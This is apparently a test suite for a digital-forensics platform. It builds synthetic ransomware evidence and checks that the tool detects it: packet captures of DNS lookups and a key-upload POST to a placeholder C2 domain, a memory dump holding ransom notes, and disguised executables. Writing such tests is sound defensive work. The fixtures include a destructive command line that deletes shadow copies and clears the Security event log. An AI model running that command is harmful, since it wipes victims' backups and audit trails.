import io
import os
import struct
import sys
import tempfile
import time
import unittest
import zipfile

tmp_dir = tempfile.mkdtemp(prefix="fx_multi_test_")
os.environ["FORENSIC_DATA_DIR"] = tmp_dir
os.environ["BLOCK_DIFFICULTY"] = "2"
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from backend.app import create_app
from forensic_engine.pcap import parse_pcap
from forensic_engine.memory import analyze_memory
from forensic_engine.archive import analyze_archive
from forensic_engine.single_file import analyze_file


class TestMultiEvidenceE2E(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.app = create_app()
        cls.c = cls.app.test_client()
        reg = cls.c.post("/api/auth/register", json={"username": "forensic_analyst", "password": "Password123!"}).get_json()
        cls.H = {"Authorization": "Bearer " + reg["token"]}

    def test_01_pcap_forensic_parser(self):
        buf = bytearray()
        # Little-endian standard PCAP magic: 0xD4C3B2A1
        buf.extend(struct.pack("<IHHiIII", 0xD4C3B2A1, 2, 4, 0, 0, 65535, 1))

        # Packet 1: DNS query over UDP
        eth = b"\x00\x11\x22\x33\x44\x55\x66\x77\x88\x99\xaa\xbb\x08\x00"
        ip = bytes([0x45, 0x00, 0x00, 0x3c, 0x12, 0x34, 0x00, 0x00, 0x40, 0x11, 0x00, 0x00,
                    192, 168, 1, 50, 8, 8, 8, 8])
        udp = struct.pack("!HHHH", 54321, 53, 28, 0)
        dns_query = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x0ec2-evil-domain\x03com\x00\x00\x01\x00\x01"
        pkt1_payload = eth + ip + udp + dns_query
        buf.extend(struct.pack("<IIII", 1700000000, 100000, len(pkt1_payload), len(pkt1_payload)))
        buf.extend(pkt1_payload)

        # Packet 2: HTTP POST to /upload_keys
        http_data = b"POST /api/v1/upload_keys HTTP/1.1\r\nHost: c2-evil-domain.com\r\nUser-Agent: RansomwareCryptor/2.1\r\n\r\nkey_data=XYZ"
        tcp = struct.pack("!HHIIBBHHH", 49152, 80, 1000, 1000, 0x50, 0x18, 65535, 0, 0)
        ip2 = bytes([0x45, 0x00, 0x00, 0x50, 0x12, 0x35, 0x00, 0x00, 0x40, 0x06, 0x00, 0x00,
                     192, 168, 1, 50, 198, 51, 100, 1])
        pkt2_payload = eth + ip2 + tcp + http_data
        buf.extend(struct.pack("<IIII", 1700000060, 200000, len(pkt2_payload), len(pkt2_payload)))
        buf.extend(pkt2_payload)

        res = parse_pcap(bytes(buf))
        self.assertEqual(res["statistics"]["packet_count"], 2)
        self.assertTrue(any("c2-evil-domain.com" in q.get("query", "") for q in res["dns_queries"]))
        self.assertTrue(any(h.get("path") == "/api/v1/upload_keys" for h in res["http_requests"]))
        self.assertTrue(len(res["timeline_events"]) >= 2)

    def test_02_memory_dump_analyzer(self):
        mem_path = os.path.join(tmp_dir, "test_mem.dmp")
        mem_data = bytearray(b"\x00" * 8192)
        pe_header = b"MZ" + b"\x00" * 58 + struct.pack("<I", 0x80) + b"\x00" * (0x80 - 64)
        pe_header += b"PE\x00\x00" + struct.pack("<HHIIIHH", 0x014c, 3, 0, 0, 0, 0, 0x0002)
        mem_data[1024:1024 + len(pe_header)] = pe_header

        cmd = b"vssadmin delete shadows /all /quiet && wevtutil cl Security"
        mem_data[3000:3000 + len(cmd)] = cmd

        note = b"All your documents have been encrypted! Send 0.5 BTC to 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa or visit http://darklock7z32j.onion"
        mem_data[4000:4000 + len(note)] = note

        rnd = os.urandom(1024)
        mem_data[6000:6000 + len(rnd)] = rnd

        with open(mem_path, "wb") as f:
            f.write(mem_data)

        res = analyze_memory(mem_path)
        self.assertTrue(len(res["carved_pes"]) >= 1)
        self.assertTrue(any(i.get("rule_id") == "VSSADMIN_DELETE_SHADOWS" for i in res["indicators"]))
        self.assertTrue(any(i.get("rule_id") == "WEVTUTIL_CLEAR_LOG" for i in res["indicators"]))

    def test_03_archive_inspector(self):
        zip_path = os.path.join(tmp_dir, "test_archive.zip")
        with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("annual_report.pdf.locked", os.urandom(2048))
            zf.writestr("customer_db.sqlite.crypto", os.urandom(2048))
            zf.writestr("README_HOW_TO_RESTORE.txt", "Your network was encrypted. Contact support at lock@onion.to")
            zf.writestr("normal_doc.txt", "This is a benign corporate document for inspection.")

        out_dir = os.path.join(tmp_dir, "carved_zip")
        res = analyze_archive(zip_path, recovery_dir=out_dir)
        self.assertEqual(len(res["items"]), 4)
        self.assertTrue(len(res["carved_files"]) >= 1)
        self.assertTrue(any(i.get("rule_id") == "ARCH_RANSOM_EXTENSION" for i in res["indicators"]))
        self.assertTrue(any(i.get("rule_id") == "ARCH_RANSOM_NOTE" for i in res["indicators"]))

    def test_04_single_file_inspector(self):
        file_path = os.path.join(tmp_dir, "invoice.jpg")
        pe_bytes = b"MZ" + b"\x00" * 58 + struct.pack("<I", 0x80) + b"\x00" * 60 + b"PE\x00\x00" + b"\x00" * 500
        with open(file_path, "wb") as f:
            f.write(pe_bytes)

        res = analyze_file(file_path, "invoice.jpg")
        self.assertEqual(res["metadata"]["true_type"], "pe")
        self.assertTrue(any(i.get("rule_id") == "FILE_EXT_MISMATCH" for i in res["indicators"]))

    def test_05_end_to_end_pipeline_multi_evidence(self):
        # 1. Create Investigation Case
        c_res = self.c.post("/api/cases", json={
            "title": "Incident 409 - Multi-Source Post-Ransomware Investigation",
            "case_number": "CASE-2026-0409",
            "priority": "critical"
        }, headers=self.H)
        self.assertEqual(c_res.status_code, 200)
        case_id = c_res.get_json()["id"]

        # 2. Upload PCAP evidence
        pcap_buf = bytearray()
        pcap_buf.extend(struct.pack("<IHHiIII", 0xD4C3B2A1, 2, 4, 0, 0, 65535, 1))
        eth = b"\x00\x11\x22\x33\x44\x55\x66\x77\x88\x99\xaa\xbb\x08\x00"
        ip = bytes([0x45, 0x00, 0x00, 0x3c, 0x12, 0x34, 0x00, 0x00, 0x40, 0x11, 0x00, 0x00, 192, 168, 1, 50, 8, 8, 8, 8])
        udp = struct.pack("!HHHH", 54321, 53, 28, 0)
        dns = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x0ec2-lock-server\x03com\x00\x00\x01\x00\x01"
        payload = eth + ip + udp + dns
        pcap_buf.extend(struct.pack("<IIII", 1700000000, 100000, len(payload), len(payload)))
        pcap_buf.extend(payload)

        ev_res = self.c.post(f"/api/cases/{case_id}/evidence", data={
            "file": (io.BytesIO(bytes(pcap_buf)), "network_capture.pcap"),
            "kind": "network_pcap",
            "source_description": "Perimeter firewall tap capture"
        }, headers=self.H)
        self.assertEqual(ev_res.status_code, 200)
        ev_id = ev_res.get_json()["id"]

        # 3. Start analysis on PCAP
        an_res = self.c.post(f"/api/evidence/{ev_id}/analyze", json={}, headers=self.H)
        self.assertEqual(an_res.status_code, 200)
        run_id = an_res.get_json()["run_id"]

        # Wait for completion
        for _ in range(60):
            r_status = self.c.get(f"/api/runs/{run_id}", headers=self.H).get_json()
            if r_status["status"] in ("completed", "failed"):
                break
            time.sleep(0.5)

        self.assertEqual(r_status["status"], "completed")

        # 4. Verify Timeline Events populated
        tl_res = self.c.get(f"/api/runs/{run_id}/timeline", headers=self.H)
        self.assertEqual(tl_res.status_code, 200)
        self.assertTrue(tl_res.get_json()["total"] >= 1)

        # 5. Verify CSV exports
        csv_tl = self.c.get(f"/api/runs/{run_id}/timeline/export.csv", headers=self.H)
        self.assertEqual(csv_tl.status_code, 200)
        self.assertIn("text/csv", csv_tl.content_type)
        self.assertIn("EventType", csv_tl.data.decode("utf-8"))

        csv_ind = self.c.get(f"/api/runs/{run_id}/indicators/export.csv", headers=self.H)
        self.assertEqual(csv_ind.status_code, 200)
        self.assertIn("text/csv", csv_ind.content_type)

        csv_crv = self.c.get(f"/api/runs/{run_id}/carved/export.csv", headers=self.H)
        self.assertEqual(csv_crv.status_code, 200)
        self.assertIn("text/csv", csv_crv.content_type)

        # 6. Verify HTML Report Generation
        rep_html = self.c.post(f"/api/runs/{run_id}/report", json={"fmt": "html"}, headers=self.H)
        self.assertEqual(rep_html.status_code, 200)
        rep_id = rep_html.get_json()["id"]

        # Download generated report
        dl_res = self.c.get(f"/api/reports/{rep_id}/download", headers=self.H)
        self.assertEqual(dl_res.status_code, 200)
        self.assertIn("BITLOOM", dl_res.data.decode("utf-8"))

        # 7. Upload and Analyze Memory Dump evidence
        mem_buf = bytearray(b"\x00" * 4096)
        mem_buf[100:135] = b"vssadmin delete shadows /all /quiet"
        mem_buf[200:252] = b"1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"
        mem_ev = self.c.post(f"/api/cases/{case_id}/evidence", data={
            "file": (io.BytesIO(bytes(mem_buf)), "srv_memory.dmp"),
            "kind": "memory_dump",
            "source_description": "RAM acquisition from infected host"
        }, headers=self.H)
        self.assertEqual(mem_ev.status_code, 200)
        mem_ev_id = mem_ev.get_json()["id"]

        mem_an = self.c.post(f"/api/evidence/{mem_ev_id}/analyze", json={}, headers=self.H)
        self.assertEqual(mem_an.status_code, 200)
        mem_run_id = mem_an.get_json()["run_id"]

        for _ in range(60):
            r_mem = self.c.get(f"/api/runs/{mem_run_id}", headers=self.H).get_json()
            if r_mem["status"] in ("completed", "failed"):
                break
            time.sleep(0.5)

        self.assertEqual(r_mem["status"], "completed")

        # Verify indicators and timeline from memory dump
        ind_res = self.c.get(f"/api/runs/{mem_run_id}/indicators", headers=self.H).get_json()
        self.assertTrue(ind_res["total"] >= 1)
        self.assertTrue(any("vssadmin" in i["reason"].lower() or "shadow" in i["reason"].lower() for i in ind_res["items"]))


if __name__ == "__main__":
    unittest.main()
